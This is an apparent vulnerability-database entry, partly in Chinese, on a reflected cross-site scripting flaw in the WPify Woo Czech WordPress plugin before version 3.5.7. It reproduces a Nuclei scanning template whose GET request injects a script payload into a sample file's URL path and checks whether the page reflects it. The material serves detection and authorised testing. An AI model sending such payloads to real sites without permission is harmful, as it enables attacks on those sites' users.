---
title: 'wpify-woo-czech-xss: WordPress WPify Woo Czech <3.5.7 - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: wordpress
product: WordPress WPify Woo Czech
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wpify-woo-czech-xss.yaml
biupoc_url: https://poc.biu.life/ti/2ecNrw7r8IQAmdWQ8gcflU_gmuwnu8D_cCjEiwVGKboPU_AFZsN435WbkbGwnsYmmtZQiHi8XLPqoa5S1tcVTaCEbFhGx7ONkSpB-TCtkYXWhjIXS9i2ZnkxoEzisbo
references:
- https://wpscan.com/vulnerability/5c66c32b-22f2-4b59-a6b2-b8da944cdc3c/
- https://wpscan.com/plugin/wpify-woo/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/wpify-woo/wpify-woo-czech-356-reflected-cross-site-scripting
- https://solidwp.com/blog/wordpress-vulnerability-report-may-18-2022/
- https://focuswp.co/watch-out-wednesday-may-18-2022/
- https://seguridadwp.es/vulnerabilidades-wp/2022/05/wpify-woo-wpify-woo-czech-3-5-6-reflected-cross-site-scripting-42b35c50
- https://wordpress.org/plugins/wpify-woo/
---

# wpify-woo-czech-xss: WordPress WPify Woo Czech <3.5.7 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/2ecNrw7r8IQAmdWQ8gcflU_gmuwnu8D_cCjEiwVGKboPU_AFZsN435WbkbGwnsYmmtZQiHi8XLPqoa5S1tcVTaCEbFhGx7ONkSpB-TCtkYXWhjIXS9i2ZnkxoEzisbo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WordPress WPify Woo Czech
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress WPify Woo Czech plugin before 3.5.7 contains a cross-site scripting vulnerability. The plugin uses the Vies library 2.2.0, which has a sample file outputting $_SERVER['PHP_SELF'] in an attribute without being escaped first. The issue is only exploitable when the web server has the PDO driver installed and write access to the example directory.

## PoC

```yaml
id: wpify-woo-czech-xss

info:
  name: WordPress WPify Woo Czech <3.5.7 - Cross-Site Scripting
  author: Akincibor
  severity: high
  description: WordPress WPify Woo Czech plugin before 3.5.7 contains a cross-site scripting vulnerability. The plugin uses the Vies library 2.2.0, which has a sample file outputting $_SERVER['PHP_SELF'] in an attribute without being escaped first. The issue is only exploitable when the web server has the PDO driver installed and write access to the example directory.
  reference:
    - https://wpscan.com/vulnerability/5c66c32b-22f2-4b59-a6b2-b8da944cdc3c
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-79
  metadata:
    verified: true
    max-request: 1
  tags: wp,wordpress,xss,wp-plugin,wpify,wpscan,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/wp-content/plugins/wpify-woo/deps/dragonbe/vies/examples/async_processing/queue.php/"><script>alert(document.domain)</script>'

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"><script>alert(document.domain)</script>'
          - 'Add a new VAT ID to the queue'
        condition: and

      - type: word
        part: header
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100b18b6e7e112d0fa9f18f022f3e01717bd0743a4c1d3a8140dc25065df07f7a1e022100ee845da4860f5c433ec1d92a469e21481a6b5df34cfc32b8fc36c1c52fed83b4:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wpify-woo-czech-xss-wordpress-wpify-woo-czech-3-5-7-cross-site-scripting.yaml`](../../pocs/2025/2025_wpify-woo-czech-xss-wordpress-wpify-woo-czech-3-5-7-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wpify-woo-czech-xss.yaml
- https://wpscan.com/vulnerability/5c66c32b-22f2-4b59-a6b2-b8da944cdc3c/
- https://wpscan.com/plugin/wpify-woo/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/wpify-woo/wpify-woo-czech-356-reflected-cross-site-scripting
- https://solidwp.com/blog/wordpress-vulnerability-report-may-18-2022/
- https://focuswp.co/watch-out-wednesday-may-18-2022/
- https://seguridadwp.es/vulnerabilidades-wp/2022/05/wpify-woo-wpify-woo-czech-3-5-6-reflected-cross-site-scripting-42b35c50
- https://wordpress.org/plugins/wpify-woo/
